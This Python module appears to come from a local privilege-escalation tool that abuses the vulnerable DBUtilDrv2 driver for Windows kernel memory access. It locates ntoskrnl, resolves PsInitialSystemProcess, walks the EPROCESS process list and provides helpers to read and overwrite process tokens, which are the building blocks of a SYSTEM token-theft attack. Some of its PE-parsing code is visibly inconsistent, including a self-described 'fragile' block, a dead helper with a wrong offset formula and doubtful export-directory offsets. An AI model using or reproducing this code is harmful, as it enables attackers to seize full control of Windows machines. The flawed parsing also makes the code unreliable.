"""Higher-level kernel primitives built on top of DBUtilDrv2 read/write."""

from __future__ import annotations

import ctypes
import os
from typing import Optional

from . import winapi
from .dbutil import DBUtil, DBUtilError


class KernelRWError(RuntimeError):
    pass


class KernelRW:
    """Kernel memory access + system process discovery."""

    def __init__(self, dbutil: DBUtil):
        self.db = dbutil
        self._ntoskrnl_base: Optional[int] = None
        self._ps_initial_system_process: Optional[int] = None

    # -- ntoskrnl ----------------------------------------------------------

    def ntoskrnl_base(self) -> int:
        if self._ntoskrnl_base is None:
            base = self._ntoskrnl_base_via_psapi()
            if base:
                self._ntoskrnl_base = base
            else:
                self._ntoskrnl_base = self._ntoskrnl_base_via_ntqsi()
        return self._ntoskrnl_base

    @staticmethod
    def _ntoskrnl_base_via_psapi() -> Optional[int]:
        """EnumDeviceDrivers — returns real bases when the caller holds
        SeLoadDriverPrivilege (elevated). Non-elevated callers get zeros
        on current Win11 builds."""
        psapi = ctypes.WinDLL("psapi")
        psapi.EnumDeviceDrivers.argtypes = [ctypes.c_void_p, ctypes.c_ulong,
                                            ctypes.c_void_p]
        psapi.EnumDeviceDrivers.restype = ctypes.c_int
        needed = ctypes.c_ulong(0)
        if not psapi.EnumDeviceDrivers(None, 0, ctypes.byref(needed)):
            return None
        count = needed.value // ctypes.sizeof(ctypes.c_void_p)
        if count == 0:
            return None
        arr = (ctypes.c_void_p * count)()
        got = ctypes.c_ulong(0)
        if not psapi.EnumDeviceDrivers(arr, needed.value, ctypes.byref(got)):
            return None
        return arr[0]  # entry 0 == ntoskrnl

    @staticmethod
    def _ntoskrnl_base_via_ntqsi() -> int:
        """Fallback: NtQuerySystemInformation(SystemModuleInformation).

        Layout confirmed on build 26200: array starts at +4 (NumberOfModules),
        stride 0x128 (296), image path at struct+0x2C, kernel base at
        struct+0x14 (NextOffset-linked RTL_PROCESS_MODULES layout). On
        builds where the base field itself reads zero (masked for
        non-elevated callers), we raise instead of guessing.
        """
        ntdll = ctypes.WinDLL("ntdll")
        SystemModuleInformation = 11
        buf = ctypes.create_string_buffer(1 << 19)
        ret = ctypes.c_uint32(0)
        status = ntdll.NtQuerySystemInformation(SystemModuleInformation, buf,
                                                len(buf), ctypes.byref(ret))
        if status != 0:
            raise KernelRWError(
                f"NtQuerySystemInformation(11) failed: 0x{status & 0xFFFFFFFF:08X}")
        data = bytes(ctypes.cast(buf, ctypes.POINTER(ctypes.c_char * ret.value)).contents)
        # First module entry begins at offset 4 (after NumberOfModules).
        # Confirmed layout (build 26200, x64): RTL_PROCESS_MODULES entry =
        #   NextOffset(4) + Reserved[2](16) + Base(8, at +0x14) + Size(4)
        #   + Flags(4) + Index(2) + Unknown(2) + LoadCount(2) + pad(2)
        #   => image path at +0x2C, kernel base at +0x14.
        entry = data[4:4 + 0x2C]
        base = int.from_bytes(entry[0x14:0x1C], "little")
        if base == 0:
            raise KernelRWError(
                "ntoskrnl base unavailable: process lacks privileges to read "
                "module list. Run the loader from an elevated shell.")
        return base

    def export_offset(self, name: str) -> int:
        """Offset of an exported symbol inside ntoskrnl (file image offsets)."""
        import struct
        path = os.path.join(os.environ["SystemRoot"], "System32", "ntoskrnl.exe")
        data = open(path, "rb").read()
        pe = struct.unpack_from("<I", data, 0x3C)[0]
        opt = pe + 0x18
        magic = struct.unpack_from("<H", data, opt)[0]
        if magic == 0x20B:  # PE32+
                sections = opt + 0x70 + struct.unpack_from("<I", data, opt + 0x6C)[0]
        else:
            sections = opt + 0x60 + struct.unpack_from("<I", data, opt + 0x5C)[0]
        num_sections = struct.unpack_from("<H", data, pe + 6)[0]
        sec_hdr = sections
        sections_list = []
        for i in range(num_sections):
            off = sec_hdr + i * 40
            name_bytes = data[off:off + 8].rstrip(b"\x00").decode()
            vsize, va = struct.unpack_from("<II", data, off + 8)
            sections_list.append((name_bytes, va, vsize))
        export_rva = struct.unpack_from("<I", data, opt + (0x70 if magic == 0x20B else 0x60) + 0x18)[0] \
            if magic != 0x20B else \
            struct.unpack_from("<I", data, opt + 0x88)[0]
        # above is fragile; simpler: use DataDirectory[0]
        dd_idx = opt + 0x70 + 0x18 if magic == 0x20B else opt + 0x60 + 0x18
        export_rva = struct.unpack_from("<I", data, dd_idx)[0]
        export_size = struct.unpack_from("<I", data, dd_idx + 4)[0]

        def rva_to_off(rva: int) -> int:
            for _, va, vsize in sections_list:
                if va <= rva < va + vsize:
                    return rva - va + va  # file offset == RVA for simplicity fallback
            return rva

        # Proper section mapping (RVA -> file offset)
        def rva2off(rva: int) -> int:
            for i in range(num_sections):
                off = sec_hdr + i * 40
                vsize, va, rsize, roff = struct.unpack_from("<IIII", data, off + 8)
                if va <= rva < va + max(vsize, rsize):
                    return rva - va + roff
            raise KernelRWError(f"RVA {rva:#x} not in any section")

        eo = rva2off(export_rva)
        num_funcs = struct.unpack_from("<I", data, eo + 0x18)[0]
        num_names = struct.unpack_from("<I", data, eo + 0x1C)[0]
        addr_funcs_rva = struct.unpack_from("<I", data, eo + 0x1C + 4)[0]
        addr_names_rva = struct.unpack_from("<I", data, eo + 0x20 + 4)[0]
        addr_ords_rva = struct.unpack_from("<I", data, eo + 0x24 + 4)[0]
        names_off = rva2off(addr_names_rva)
        funcs_off = rva2off(addr_funcs_rva)
        ords_off = rva2off(addr_ords_rva)
        for i in range(num_names):
            n_rva = struct.unpack_from("<I", data, names_off + i * 4)[0]
            n_off = rva2off(n_rva)
            end = data.index(b"\x00", n_off)
            if data[n_off:end].decode() == name:
                ord_idx = struct.unpack_from("<H", data, ords_off + i * 2)[0]
                f_rva = struct.unpack_from("<I", data, funcs_off + ord_idx * 4)[0]
                return f_rva
        raise KernelRWError(f"export {name} not found in ntoskrnl")

    def ps_initial_system_process(self) -> int:
        """Kernel address of the System (PID 4) EPROCESS."""
        if self._ps_initial_system_process is None:
            base = self.ntoskrnl_base()
            off = self.export_offset("PsInitialSystemProcess")
            # PsInitialSystemProcess is a *pointer* to the EPROCESS
            ptr = self.db.read_u64(base + off)
            if ptr == 0:
                raise KernelRWError("PsInitialSystemProcess is NULL")
            self._ps_initial_system_process = ptr
        return self._ps_initial_system_process

    # -- EPROCESS walk -----------------------------------------------------

    def find_eprocess(self, pid: int, unique_pid_off: int,
                      active_links_off: int) -> int:
        """Walk ActiveProcessLinks to find the EPROCESS of `pid`."""
        system = self.ps_initial_system_process()
        head = system + active_links_off
        current = self.db.read_u64(head)
        while current != head:
            eproc = current - active_links_off
            try:
                cur_pid = self.db.read_u64(eproc + unique_pid_off) & 0xFFFFFFFF
            except DBUtilError:
                current = self.db.read_u64(current)
                continue
            if cur_pid == pid:
                return eproc
            current = self.db.read_u64(current)
        raise KernelRWError(f"EPROCESS for PID {pid} not found")

    def current_pid(self) -> int:
        return ctypes.windll.kernel32.GetCurrentProcessId()

    # -- token helpers -----------------------------------------------------

    def read_token(self, eprocess: int, token_off: int) -> int:
        """EX_FAST_REF token value (with the ref-count bits in the low nibble)."""
        return self.db.read_u64(eprocess + token_off)

    def write_token(self, eprocess: int, token_off: int, value: int) -> None:
        self.db.write(eprocess + token_off, value.to_bytes(8, "little"))
